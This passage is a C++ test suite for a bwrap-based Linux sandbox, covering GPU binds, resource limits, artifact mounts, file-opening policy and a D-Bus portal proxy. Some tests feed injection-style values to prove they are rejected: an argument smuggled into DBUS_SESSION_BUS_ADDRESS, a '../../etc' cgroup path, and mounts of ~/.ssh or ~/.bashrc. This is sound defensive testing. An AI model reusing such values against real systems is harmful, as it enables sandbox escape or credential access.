        CHECK(!has_seq(a, {"--ro-bind", "/sys/class/kfd", "/sys/class/kfd"}));
        CHECK(has_seq(a, {"--dir", (d + "/dev/dri")}));
        const auto at = [&](const std::string& w) { return std::find(a.begin(), a.end(), w) - a.begin(); };
        CHECK(at("--dev") < at("--dev-bind") && at("--dir") < at("--dev-bind"));
        CHECK(on.b.pretty().find("--dev-bind " + render.string()) != std::string::npos);
        Policy held(u, {render.string()});                                             // [fs] deny holds one node back
        c.policy = &held;
        const Strings h = build_plan(parse_profile(head + "[gpu]\nmode = amdgpu\n", "t"), c).b.args();
        CHECK(has_seq(h, {"--dev-bind", kfd.string(), kfd.string()}) && !has_seq(h, {"--dev-bind", render.string(), render.string()}));
        // Only the canonical KFD topology subtree is ever a candidate for read-only exposure.
        fs::create_directories(d + "/sys/class/kfd/kfd/topology/nodes/0");
        CHECK(kfd_topology_sysfs(d + "/sys") == fs::canonical(d + "/sys/class/kfd/kfd/topology"));
        CHECK(kfd_topology_sysfs(d + "/nosys").empty());
        // libdrm verifies render nodes through /sys/dev/char/226:<minor>/device.
        fs::create_directories(d + "/sys/dev/char/226:128/device/drm/renderD128");
        CHECK(drm_pci_sysfs("renderD128", d + "/sys") == fs::canonical(d + "/sys/dev/char/226:128/device"));
        CHECK(drm_pci_sysfs("renderD999", d + "/sys").empty());
        CHECK(drm_pci_sysfs("card0", d + "/sys").empty());
        fs::remove_all(d);
    });

    test("limits: parsing, cgroup v2 discovery and backend argv", [] {
        const std::string head = "[profile]\nname=t\ncommand=sh\n[bin]\nallow = sh\n";
        CHECK(parse_profile(head, "t").limits.empty());
        Profile on = parse_profile(head + "[limits]\nmemory = 8G\ncpus = 4\npids = 512\nmemlock = 64G\n", "t");
        CHECK(on.limits.memory_bytes == 8ull * 1024 * 1024 * 1024 && on.limits.cpus == 4 && on.limits.pids == 512);
        CHECK(on.limits.memlock_bytes == 64ull * 1024 * 1024 * 1024);
        CHECK(!on.limits.empty());
        for (const char* bad : {"[limits]\nmemory = 0\n", "[limits]\nmemory = 8.5G\n", "[limits]\nmemory = 8X\n",
                                "[limits]\nmemory = 8G\nmemory = 4G\n", "[limits]\ncpus = 0\n", "[limits]\ncpus = 2048\n",
                                "[limits]\npids = -1\n", "[limits]\npids = nope\n", "[limits]\nmemlock = 0\n",
                                "[limits]\nmemlock = 64G\nmemlock = 32G\n", "[limits]\nvram = 8G\n"})
            THROWS(ProfileError, parse_profile(head + bad, "t"));
        unsigned long long b = 0; std::string err;
        CHECK(parse_memory_size("512M", b, err) && b == 512ull * 1024 * 1024);
        CHECK(parse_memory_size("8GiB", b, err) && b == 8ull * 1024 * 1024 * 1024);
        CHECK(parse_memory_size("1048576", b, err) && b == 1048576);
        CHECK(!parse_memory_size("", b, err) && !parse_memory_size("0", b, err) && !parse_memory_size("1Z", b, err));
        ResourceLimits rl; rl.memory_bytes = 1024; rl.cpus = 2; rl.pids = 3;
        CHECK((required_controllers(rl) == Strings{"memory", "cpu", "pids"}));
        CHECK(describe_limits(rl).find("cpus=2") != std::string::npos);
        ResourceLimits ml; ml.memlock_bytes = 64ull << 30;
        CHECK(required_controllers(ml).empty() && describe_limits(ml).find("memlock=64 GiB") != std::string::npos);
        const unsigned long long inf = static_cast<unsigned long long>(RLIM_INFINITY);
        const unsigned long long g64 = 64ull << 30, g32 = 32ull << 30, m8 = 8ull << 20;
        CHECK(select_memlock(0, 0) == 0);
        CHECK(select_memlock(g64, 0) == g64);
        CHECK(select_memlock(0, g32) == g32);
        CHECK(select_memlock(g64, g32) == g32);
        THROWS(Error, select_memlock(g32, g64));
        CHECK(memlock_host_problem(0, m8, m8).empty());
        CHECK(memlock_host_problem(g64, m8, inf).empty());
        CHECK(memlock_host_problem(g64, m8, g64).empty());
        const std::string mhp = memlock_host_problem(g64, m8, m8);
        CHECK(mhp.find("limits.d") != std::string::npos && mhp.find("ulimit -l unlimited") == std::string::npos);
        CHECK((prlimit_memlock_prefix(g64) == Strings{"prlimit", "--memlock=68719476736:68719476736", "--"}));
        const Strings fb = memlock_sudo_fallback_argv(fake_user(), g64, {"bwrap", "--", "sh"});
        CHECK(has_seq(fb, {"sudo", "-k", "prlimit", "--memlock=68719476736:68719476736", "--", "setpriv", "--reuid=1000",
                           "--regid=1000", "--init-groups", "--", "bwrap", "--", "sh"}));
        CHECK(!has_seq(fb, {"setsid", "-w", "-c", "--"}));
        {
            NetnsConfig nc;
            nc.ns_name = "hf-wrap-test";
            NetNs nn(fake_user(), nc);
            const Strings nw = nn.wrap({"bwrap"}, true, g64);
            CHECK(has_seq(nw, {"prlimit", "--memlock=68719476736:68719476736", "--", "setpriv", "--reuid=1000",
                               "--regid=1000", "--init-groups", "--", "setsid", "-w", "-c", "--", "bwrap"}));
        }
        {
            struct rlimit before{};
            if (::getrlimit(RLIMIT_MEMLOCK, &before) == 0) {
                unsigned long long target = 1ull << 20;
                if (before.rlim_max != RLIM_INFINITY && target > static_cast<unsigned long long>(before.rlim_max))
                    target = (static_cast<unsigned long long>(before.rlim_max) / 1024) * 1024;
                if (target > 0) {
                    ResourceLimits only_memlock; only_memlock.memlock_bytes = target;
                    const LimitLaunch ll = apply_resource_limits(only_memlock, fake_user(), {"true"}, true);
                    CHECK(ll.memlock_bytes == target && !ll.scope && ll.argv == Strings{"true"});

                    char tmpl2[] = "/tmp/hf-rl-XXXXXX";
                    const std::string rd = mkdtemp(tmpl2);
                    const std::string out = rd + "/ulimit";
                    const std::string cmd = "ulimit -S -l > '" + out + "'; ulimit -H -l >> '" + out + "'";
                    const pid_t cp = spawn({"/bin/sh", "-c", cmd}, true, {}, target);
                    CHECK(wait_child(cp) == 0);
                    const std::string got = read_file(out);
                    const Strings lines = split_ws(got);
                    CHECK(lines.size() == 2);
                    if (lines.size() == 2) {
                        const unsigned long long soft_kib = std::stoull(lines[0]);
                        const unsigned long long hard_kib = std::stoull(lines[1]);
                        CHECK(soft_kib * 1024 == target && hard_kib * 1024 == target);
                    }
                    struct rlimit after{};
                    CHECK(::getrlimit(RLIMIT_MEMLOCK, &after) == 0);
                    CHECK(after.rlim_cur == before.rlim_cur && after.rlim_max == before.rlim_max);
                    fs::remove_all(rd);
                }
            }
        }
        const Strings sa = systemd_run_argv("/usr/bin/systemd-run", rl, {"bwrap", "--", "sh"});
        CHECK(has_seq(sa, {"--user", "--scope", "--quiet"}));
        CHECK(std::find(sa.begin(), sa.end(), "--property=MemoryMax=1024") != sa.end());
        CHECK(std::find(sa.begin(), sa.end(), "--property=CPUQuota=200%") != sa.end());
        CHECK(std::find(sa.begin(), sa.end(), "--property=TasksMax=3") != sa.end());
        CHECK(has_seq(sa, {"--", "bwrap", "--", "sh"}));

        char tmpl[] = "/tmp/hf-lim-XXXXXX";
        const std::string d = mkdtemp(tmpl);
        const fs::path root = fs::path(d) / "cg", proc = fs::path(d) / "cgroup", parent = root / "user.slice/s.scope";
        fs::create_directories(parent);
        write_file(root / "cgroup.controllers", "cpu memory pids\n", 0644);
        write_file(parent / "cgroup.controllers", "cpu memory pids\n", 0644);
        write_file(parent / "cgroup.subtree_control", "", 0644);
        write_file(proc, "5:memory:/\n0::/user.slice/s.scope\n", 0644);
        fs::create_directories(fs::path(d) / "run/systemd");
        write_file(fs::path(d) / "run/systemd/private", "", 0600);
        LimitHostInfo h = detect_limit_host(root, proc, "/usr/bin/systemd-run", fs::path(d) / "run");
        CHECK(h.cgroup_v2 && h.cgroup_parent == parent && h.systemd_run && h.user_systemd);
        CHECK((h.controllers == Strings{"cpu", "memory", "pids"}));
        write_file(proc, "0::/../../etc\n", 0644);                                   // never escape the cgroup mount
        CHECK(detect_limit_host(root, proc, {}, {}).cgroup_parent.empty());
        write_file(proc, "5:memory:/\n", 0644);                                      // v1/hybrid: no unified path
        CHECK(!detect_limit_host(root, proc, {}, {}).cgroup_v2 || detect_limit_host(root, proc, {}, {}).cgroup_parent.empty());
        {
            CgroupScope sc;
            CHECK(sc.create(parent, rl, err));
            CHECK(read_file(sc.dir() / "memory.max") == "1024\n");
            CHECK(read_file(sc.dir() / "cpu.max") == "200000 100000\n");
            CHECK(read_file(sc.dir() / "pids.max") == "3\n");
            CHECK(sc.procs() == sc.dir() / "cgroup.procs");
            fs::remove_all(sc.dir());                                                // destructor sees ENOENT and stays quiet
        }
        fs::remove_all(d);
    });

    test("recipes: shared outputs resolved once, mounted read-only, dry-run fails closed on missing or stale", [] {
        DataRoot r;
        write_file(r.d + "/recipe/toy.profile",
                   "[recipe]\ndescription = toy data\nos = alpine-x\nshared = yes\ncache = yes\n[build]\nrun = mkdir -p \"$ARTIFACT_DIR\" && echo hi > \"$ARTIFACT_DIR/x\"\n", 0644);
        write_file(r.d + "/recipe/wrongos.profile", "[recipe]\nos = alpine-y\nshared = yes\n[build]\nrun = true\n", 0644);
        Profile p = parse_profile("[profile]\nname=t\nmode=bundle\nos=alpine-x\ncommand=sh\n[recipes]\nuse = toy toy\n", "t");
        resolve_profile_data(p, {r.d});
        CHECK(p.recipes.size() == 1 && p.recipes[0].name == "toy" && p.recipes[0].os == "alpine-x" && p.recipes[0].shared);
        Profile host = parse_profile("[profile]\nname=h\ncommand=sh\n[recipes]\nuse = toy\n", "t");
        resolve_profile_data(host, {r.d});                                             // shared read-only output usable in host mode too
        CHECK(host.recipes.size() == 1);
        Profile missing = parse_profile("[profile]\nname=t\nmode=bundle\nos=alpine-x\ncommand=sh\n[recipes]\nuse = nope\n", "t");
        THROWS(ProfileError, resolve_profile_data(missing, {r.d}));
        Profile hostos = parse_profile("[profile]\nname=t\nmode=bundle\nos=alpine-x\ncommand=sh\n[recipes]\nuse = wrongos\n", "t");
        resolve_profile_data(hostos, {r.d});
        // recipe builds need a bundle OS even if the recipe names a host one
        write_file(r.d + "/recipe/bados.profile", "[recipe]\nos = fakeos-1\nshared = yes\n[build]\nrun = true\n", 0644);
        Profile bad = parse_profile("[profile]\nname=t\nmode=bundle\nos=alpine-x\ncommand=sh\n[recipes]\nuse = bados\n", "t");
        THROWS(ProfileError, resolve_profile_data(bad, {r.d}));

        User u = fake_user();
        u.home = r.d + "/home"; fs::create_directories(u.home / ".local/share/holdfast");
        Paths pa = make_paths(u, "t", "alpine-x");
        const OsDef o = load_os("alpine-x", {r.d});
        CHECK(artifact_stamp(p.recipes[0], o) == artifact_stamp(p.recipes[0], o));
        OsDef o2 = o; o2.packages.push_back("extra");
        CHECK(artifact_stamp(p.recipes[0], o) != artifact_stamp(p.recipes[0], o2));   // OS package change invalidates it
        // artifact_ensure loads the OS through the normal data search path
        const char* old = std::getenv("HOLDFAST_DATA");
        const std::string saved = old ? old : "";
        ::setenv("HOLDFAST_DATA", r.d.c_str(), 1);
        THROWS(Error, artifact_ensure(p, u, pa, false, true));                          // missing: print/check fail closed
        make_private_dir(artifact_dir(pa, "toy"));
        THROWS(Error, artifact_ensure(p, u, pa, false, true));                          // no stamp: not built by holdfast
        write_file(artifact_dir(pa, "toy") / kArtifactStamp, artifact_stamp(p.recipes[0], o) + "\n", 0600);
        artifact_ensure(p, u, pa, false, true);                                         // dry passes with matching stamp
        write_file(artifact_dir(pa, "toy") / kArtifactStamp, "stale\n", 0600);
        THROWS(Error, artifact_ensure(p, u, pa, false, true));
        THROWS(Error, artifact_adopt("toy", u, pa, {r.d}));                             // only a stamp: nothing to adopt
        write_file(artifact_dir(pa, "toy") / "files.gguf", "data", 0644);
        artifact_adopt("toy", u, pa, {r.d});                                            // explicit re-stamp of existing output
        artifact_ensure(p, u, pa, false, true);                                         // now accepted as current
        if (old) ::setenv("HOLDFAST_DATA", saved.c_str(), 1); else ::unsetenv("HOLDFAST_DATA");

        // plan mounts the shared output read-only at /artifacts/NAME after policy allows only the generated store
        write_file(artifact_dir(pa, "toy") / kArtifactStamp, artifact_stamp(p.recipes[0], o) + "\n", 0600);
        fs::create_directories(pa.rootfs / "usr/bin");
        fs::create_directories(pa.rootfs / "etc/ssl");
        Policy pol(u, {});
        pol.allow_ro(pa.data / "artifacts");
        PlanCtx c; c.user = u; c.paths = pa; c.policy = &pol; c.session = r.d + "/sess"; fs::create_directories(c.session);
        const Strings a = build_plan(p, c).b.args();
        CHECK(has_seq(a, {"--ro-bind", fs::canonical(artifact_dir(pa, "toy")).string(), "/artifacts/toy"}));
        const auto at = [&](const std::string& w) { return std::find(a.begin(), a.end(), w) - a.begin(); };
        CHECK(at("--dir") < at("--ro-bind"));
        const std::string plan_txt = build_plan(p, c).b.pretty();
        CHECK(plan_txt.find("--ro-bind " + fs::canonical(artifact_dir(pa, "toy")).string() + " /artifacts/toy") != std::string::npos);
    });

    test("plan: --open binds a single file at its own path and appends it to the command", [] {
        char tmpl[] = "/tmp/hf-plan-file-XXXXXX";
        std::string d = mkdtemp(tmpl);
        User u = fake_user(); u.uid = getuid(); u.home = d + "/home"; fs::create_directories(u.home / "docs");
        u.runtime_dir = d + "/run";
        const fs::path doc = fs::canonical(u.home) / "docs/a.md";
        write_file(doc, "x", 0644);
        const std::string head = "[profile]\nname=t\ncommand=sh -c ed\n[bin]\nallow = sh\n[fs]\nlibs=full\n";
        Policy pol(u, {});
        PlanCtx c; c.user = u; c.paths = make_paths(u, "t"); c.paths.data = d + "/data"; c.paths.home = d + "/data/home";
        c.policy = &pol; c.session = d + "/sess"; fs::create_directories(c.session);
        const Profile p = parse_profile(head, "t");
        const Strings none = build_plan(p, c).b.args();
        CHECK(!has_seq(none, {"--bind", doc.string(), doc.string()}));                      // no --open: nothing extra
        c.open_files = {doc}; c.open_args = {doc.string()};
        const Plan fp = build_plan(p, c);
        const Strings& a = fp.b.args();
        CHECK(has_seq(a, {"--bind", doc.string(), doc.string()}));                          // that file, rw, same path
        const Strings& cmd = fp.b.cmd();
        CHECK(cmd.size() == 4 && cmd[2] == "ed" && cmd[3] == doc.string());                 // last argv word, after the command
        CHECK(std::count(a.begin(), a.end(), "--bind") == std::count(none.begin(), none.end(), "--bind") + 1);   // and nothing else
        fs::create_directories(u.home / "r/.git"); write_file(u.home / "r/.git/config", "x", 0644);
        c.open_files = {fs::canonical(u.home / "r/.git/config")};
        THROWS(PolicyError, build_plan(p, c));                                              // inside a protected .git
        c.open_files = {fs::canonical(u.home) / ".bashrc"};
        write_file(c.open_files[0], "x", 0644);
        THROWS(PolicyError, build_plan(p, c));                                              // the host would run it at login
        fs::remove_all(d);
    });

    test("--open: a directory becomes the working tree, and the argument is the path the sandbox sees", [] {
        char tmpl[] = "/tmp/hf-open-XXXXXX";
        const std::string d = mkdtemp(tmpl);
        User u; u.uid = getuid(); u.gid = getgid(); u.name = "t"; u.home = d + "/home"; u.runtime_dir = d + "/run";
        for (const char* s : {"docs/sub", "other"}) fs::create_directories(u.home / s);
        const fs::path h = fs::canonical(u.home);
        for (const char* f : {"docs/a.md", "docs/sub/b.md", "other/c.md", "top.md"}) write_file(h / f, "x", 0644);
        Policy pol(u, {});
        const std::string head = "[profile]\nname=t\ncommand=sh\n[bin]\nallow = sh\n";
        const Profile single = parse_profile(head, "t");
        const Profile wide = parse_profile(head + "[desktop]\nopen_mount = dir\n", "t");

        const OpenPlan s = resolve_opens(single, {(h / "docs/a.md").string()}, pol);          // default: just that file
        CHECK(!s.tree && s.files.size() == 1 && s.args == Strings{(h / "docs/a.md").string()});
        THROWS(Error, resolve_opens(single, {(h / "docs").string()}, pol));                   // a directory needs open_mount = dir
        THROWS(Error, resolve_opens(single, {(h / "nope.md").string()}, pol));

        const OpenPlan f = resolve_opens(wide, {(h / "docs/a.md").string()}, pol);
        CHECK(f.tree == h / "docs" && f.files.empty() && f.args == Strings{"/shared/a.md"});   // its directory, seen under cwd_dest
        const OpenPlan sub = resolve_opens(wide, {(h / "docs/sub/b.md").string()}, pol);
        CHECK(sub.tree == h / "docs/sub" && sub.args == Strings{"/shared/b.md"});
        const OpenPlan dir = resolve_opens(wide, {(h / "docs").string()}, pol);
        CHECK(dir.tree == h / "docs" && dir.args == Strings{"/shared"});                       // opening the directory itself
        THROWS(Error, resolve_opens(wide, {(h / "docs/a.md").string(), (h / "other/c.md").string()}, pol));   // one tree only
        THROWS(PolicyError, resolve_opens(wide, {h.string()}, pol));                           // $HOME is never a working tree
        const OpenPlan top = resolve_opens(wide, {(h / "top.md").string()}, pol);             // its directory is $HOME: just the file
        CHECK(!top.tree && top.files.size() == 1);
        fs::remove_all(d);
    });

    test("--open: a directory is judged like a working tree, plus the places the host runs", [] {
        char tmpl[] = "/tmp/hf-dir-XXXXXX";
        const std::string d = mkdtemp(tmpl);
        User u; u.uid = getuid(); u.gid = getgid(); u.name = "t"; u.home = d + "/home"; u.runtime_dir = d + "/run";
        for (const char* s : {"docs", ".config/autostart", ".config/app", ".ssh", ".local/bin", ".local/share/notes"})
            fs::create_directories(u.home / s);
        Policy pol(u, {});
        pol.check_dir(u.home / "docs");                                                     // the normal case
        pol.check_dir(u.home / ".local/share/notes");
        THROWS(PolicyError, pol.check_dir(u.home));                                         // $HOME
        THROWS(PolicyError, pol.check_dir(u.home / ".ssh"));                                // the deny list
        THROWS(PolicyError, pol.check_dir(u.home / ".config"));                             // holds autostart
        THROWS(PolicyError, pol.check_dir(u.home / ".config/autostart"));
        THROWS(PolicyError, pol.check_dir(u.home / ".local/bin"));
        THROWS(PolicyError, pol.check_dir(u.home / ".local"));                              // holds .local/bin
        THROWS(PolicyError, pol.check_dir(u.home / "docs/missing"));
        fs::remove_all(d);
    });

    test("profile: [desktop] open_mount is file unless it says dir", [] {
        const std::string head = "[profile]\nname=t\ncommand=sh\n[bin]\nallow = sh\n";
        CHECK(!parse_profile(head, "t").desktop_open_dir);
        CHECK(!parse_profile(head + "[desktop]\nopen_mount = file\n", "t").desktop_open_dir);
        CHECK(parse_profile(head + "[desktop]\nopen_mount = dir\n", "t").desktop_open_dir);
        THROWS(ProfileError, parse_profile(head + "[desktop]\nopen_mount = any\n", "t"));
        THROWS(ProfileError, parse_profile(head + "[desktop]\nopen = dir\n", "t"));                  // the old, vaguer name is gone
    });

    test("camera: a name alone never makes a device node", [] {
        char tmpl[] = "/tmp/hf-cam-XXXXXX";
        std::string d = mkdtemp(tmpl);
        write_file(d + "/video0", "", 0600);                                            // a regular file
        fs::create_symlink("/dev/null", d + "/video1");                                 // a symlink, even to a device
        fs::create_directories(d + "/video2");
        CHECK(find_cameras(d).empty());
        CHECK(find_cameras(d + "/missing").empty());
        fs::remove_all(d);
    });

    test("screencast: the proxy passes the portal's ScreenCast calls and nothing else", [] {
        const Strings a = portal::proxy_argv("unix:path=/run/user/1000/bus", "/tmp/s/bus", 7);
        CHECK(a.size() == 12 && a[0] == "xdg-dbus-proxy" && a[1] == "--fd=7");
        CHECK(a[2] == "unix:path=/run/user/1000/bus" && a[3] == "/tmp/s/bus" && a[4] == "--filter");
        const std::string to = "org.freedesktop.portal.Desktop=";
        for (size_t i = 5; i < a.size(); ++i) {
            CHECK(a[i].rfind("--call=" + to, 0) == 0 || a[i].rfind("--broadcast=" + to, 0) == 0);   // never --talk/--own/--see
            CHECK(a[i].find("@/org/freedesktop/portal/desktop") != std::string::npos);
            CHECK(a[i].find(to + "*") == std::string::npos && a[i].find(to + "@") == std::string::npos);   // no catch-all
        }
        CHECK(std::count(a.begin(), a.end(), "--call=" + to + "org.freedesktop.portal.ScreenCast.*@/org/freedesktop/portal/desktop") == 1);

        char tmpl[] = "/tmp/hf-bus-XXXXXX";
        std::string d = mkdtemp(tmpl);
        User u = fake_user(); u.runtime_dir = d;
        const char* old = std::getenv("DBUS_SESSION_BUS_ADDRESS");
        const std::string saved = old ? old : "";
        setenv("DBUS_SESSION_BUS_ADDRESS", "unix:abstract=/tmp/dbus-x", 1);
        CHECK(portal::session_bus_address(u) == "unix:abstract=/tmp/dbus-x");
        setenv("DBUS_SESSION_BUS_ADDRESS", "--talk=org.freedesktop.systemd1", 1);       // would rewrite the filter
        THROWS(Error, portal::session_bus_address(u));
        unsetenv("DBUS_SESSION_BUS_ADDRESS");
        THROWS(Error, portal::session_bus_address(u));                                  // no bus at all
        write_file(d + "/bus", "", 0600);
        CHECK(portal::session_bus_address(u) == "unix:path=" + d + "/bus");

        // lifecycle, with a stand-in for xdg-dbus-proxy
        const std::string path = std::getenv("PATH");
        setenv("PATH", (d + ":" + path).c_str(), 1);
        // it records its arguments and pid BEFORE saying ready, so both are complete once the constructor returns
        write_file(d + "/xdg-dbus-proxy", "#!/bin/sh\nprintf '%s\\n' \"$@\" > " + d + "/argv\necho $$ > " + d + "/pid\n"
                                          "printf x > /proc/self/fd/${1#--fd=}\nexec sleep 30\n", 0700);
        pid_t pid = 0;
        {
            portal::ScreenCastProxy proxy(u, d + "/sock");                              // returns once the stand-in says ready
            pid = static_cast<pid_t>(std::stoi(read_file(d + "/pid")));
            CHECK(pid > 1 && kill(pid, 0) == 0);
            CHECK(read_file(d + "/argv").find("--filter\n") != std::string::npos);
        }
        CHECK(kill(pid, 0) != 0);                                                       // stopped and reaped
        write_file(d + "/xdg-dbus-proxy", "#!/bin/sh\nexit 1\n", 0700);
        THROWS(Error, portal::ScreenCastProxy(u, d + "/sock"));                         // fail closed, no half-started proxy
        setenv("PATH", path.c_str(), 1);
        if (!saved.empty()) setenv("DBUS_SESSION_BUS_ADDRESS", saved.c_str(), 1);
        fs::remove_all(d);
    });

    test("plan: policy blocks dangerous user mounts", [] {
        char tmpl[] = "/tmp/hf-plan2-XXXXXX";
        std::string d = mkdtemp(tmpl);
        User u = fake_user(); u.home = d + "/home"; fs::create_directories(u.home / ".ssh");
        u.runtime_dir = d + "/run";
        Policy pol(u, {});
        PlanCtx c; c.user = u; c.paths = make_paths(u, "t"); c.paths.home = d + "/h"; c.policy = &pol;
        c.session = d + "/s"; fs::create_directories(c.session);
        Profile p = parse_profile("[profile]\ncommand=sh\n[fs]\nro = " + u.home.string() + "/.ssh\n", "t");
        THROWS(PolicyError, build_plan(p, c));
        Profile q = parse_profile("[profile]\ncommand=sh\n[home]\nbind = .ssh\n", "t");
        THROWS(PolicyError, build_plan(q, c));
        Profile r = parse_profile("[profile]\ncommand=sh\n[fs]\nrw = /usr/lib\n", "t");
        THROWS(PolicyError, build_plan(r, c));
        fs::remove_all(d);
    });

    test("plan: home bind_try skips a missing source", [] {
        char tmpl[] = "/tmp/hf-plan2b-XXXXXX";
        std::string d = mkdtemp(tmpl);
        User u = fake_user(); u.home = d + "/home"; fs::create_directories(u.home / ".config/goose");
        u.runtime_dir = d + "/run";
        Policy pol(u, {});
        PlanCtx c; c.user = u; c.paths = make_paths(u, "t"); c.paths.home = d + "/h"; c.policy = &pol;
        c.session = d + "/s"; fs::create_directories(c.session);
        Profile p = parse_profile("[profile]\ncommand=sh\n[home]\nbind_try = .config/goose\nbind_try = .missing\n", "t");
        const Strings a = build_plan(p, c).b.args();       // .missing must not fail the plan
        CHECK(has_seq(a, {"--bind", fs::canonical(u.home / ".config/goose").string(), "/home/sandbox/.config/goose"}));
        CHECK(!has_seq(a, {"--bind", (u.home / ".missing").string(), "/home/sandbox/.missing"}));
        fs::remove_all(d);
    });

    test("plan: cwd mount re-binds .git read-only after the rw bind", [] {
        char tmpl[] = "/tmp/hf-plan3-XXXXXX";
        std::string d = mkdtemp(tmpl);
        User u = fake_user(); u.home = d + "/home"; u.runtime_dir = d + "/run";
        fs::create_directories(d + "/proj/.git"); fs::create_directories(d + "/proj/sub/.git");
        Policy pol(u, {});
        PlanCtx c; c.user = u; c.paths = make_paths(u, "t"); c.paths.home = d + "/h"; c.policy = &pol;
        c.session = d + "/s"; fs::create_directories(c.session);
        c.cwd = d + "/proj"; c.mount_cwd = true;
        Profile p = parse_profile("[profile]\ncommand=sh\n", "t");
        Plan pl = build_plan(p, c);
        const Strings& a = pl.b.args();
        auto pos = [&](std::initializer_list<std::string> s) { for (size_t i = 0; i + s.size() <= a.size(); ++i) { size_t j = 0; bool ok = true; for (auto& x : s) { if (a[i + j] != x) { ok = false; break; } ++j; } if (ok) return (long)i; } return -1L; };
        long rw = pos({"--bind", d + "/proj", "/shared"});
        long ro1 = pos({"--ro-bind", d + "/proj/.git", "/shared/.git"});
        long ro2 = pos({"--ro-bind", d + "/proj/sub/.git", "/shared/sub/.git"});
        CHECK(rw >= 0 && ro1 > rw && ro2 > rw);
        // $HOME as working tree is refused outright
        c.cwd = u.home; fs::create_directories(u.home);
        THROWS(PolicyError, build_plan(p, c));
        fs::remove_all(d);
    });

    test("font matching", [] {
        char tmpl[] = "/tmp/hf-font-XXXXXX";
        std::string d = mkdtemp(tmpl);
        fs::create_directories(d + "/truetype/liberation"); fs::create_directories(d + "/TTF"); fs::create_directories(d + "/noto");
        write_file(d + "/truetype/liberation/LiberationSans-Regular.ttf", "x", 0644);
        write_file(d + "/TTF/DejaVuSans.ttf", "x", 0644);
        write_file(d + "/noto/NotoSans.ttf", "x", 0644);
        auto m = match_font_files(d, {"liberation", "dejavu"});
        CHECK(m.size() == 2);
        CHECK(match_font_files(d, {}).size() == 3);                                      // fallback = any: every installed font
        fs::remove_all(d);
    });

    std::printf("\n%d checks, %d failed\n", g_run, g_fail);
    return g_fail ? 1 : 0;
}
